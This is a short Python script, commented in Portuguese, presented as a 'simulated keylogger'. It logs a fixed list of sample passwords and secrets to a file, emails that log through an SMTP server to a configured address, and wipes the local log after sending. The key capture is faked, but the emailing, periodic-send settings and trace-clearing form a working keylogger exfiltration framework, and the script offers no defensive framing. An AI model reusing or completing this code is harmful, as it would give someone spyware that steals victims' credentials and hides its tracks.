import logging
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import time
import os

# Configurações do Keylogger
log_file = "simulated_keylog.txt"
email_address = "seu_email@example.com"  # Substitua pelo seu e-mail
email_password = "sua_senha"  # Substitua pela sua senha de e-mail
smtp_server = "smtp.gmail.com"  # Servidor SMTP (ex: smtp.gmail.com para Gmail)
smtp_port = 587  # Porta SMTP (587 para TLS, 465 para SSL)
send_interval = 60  # Enviar logs a cada 60 segundos

# Configurar logging
logging.basicConfig(filename=log_file, level=logging.INFO, format="%(asctime)s: %(message)s")

def send_email(subject, body, to_email, attachment_path=None):
    msg = MIMEMultipart()
    msg["From"] = email_address
    msg["To"] = to_email
    msg["Subject"] = subject

    msg.attach(MIMEText(body, "plain"))

    if attachment_path and os.path.exists(attachment_path):
        with open(attachment_path, "rb") as attachment:
            part = MIMEText(attachment.read().decode(), "plain")
            part.add_header("Content-Disposition", f"attachment; filename= {os.path.basename(attachment_path)}")
            msg.attach(part)

    try:
        server = smtplib.SMTP(smtp_server, smtp_port)
        server.starttls()  # Habilitar segurança TLS
        server.login(email_address, email_password)
        text = msg.as_string()
        server.sendmail(email_address, to_email, text)
        server.quit()
        print(f"E-mail enviado com sucesso para {to_email}")
        return True
    except Exception as e:
        print(f"Erro ao enviar e-mail: {e}")
        return False

def simulate_key_logging():
    # Simula a captura de algumas teclas
    simulated_keys = [
        "senha123", "usuario@email.com", "minhasenhaforte", "informacao_secreta"
    ]
    for key in simulated_keys:
        logging.info(key)
        time.sleep(0.5) # Simula um pequeno atraso entre as teclas
    print(f"Simulação de captura de teclas concluída. Logs em: {log_file}")

def main():
    print("Keylogger simulado iniciado.")
    print(f"Logs serão salvos em: {log_file}")
    print(f"Logs serão enviados para: {email_address} a cada {send_interval} segundos (simulado).")

    # Simula a captura de teclas
    simulate_key_logging()

    # Tenta enviar o log por e-mail
    print(f"\nTentando enviar logs por e-mail (simulado) para {email_address}...")
    if send_email("Simulated Keylogger Logs", "Logs de teclas simulados em anexo.", email_address, log_file):
        # Se o e-mail for enviado com sucesso, limpa o arquivo de log
        if os.path.exists(log_file):
            with open(log_file, "w") as f:
                f.truncate(0)
            print(f"Arquivo de log ({log_file}) limpo após o envio.")
    else:
        print("Falha no envio do e-mail. O arquivo de log não foi limpo.")

    print("\nProcesso de Keylogger simulado concluído.")

if __name__ == "__main__":
    main()
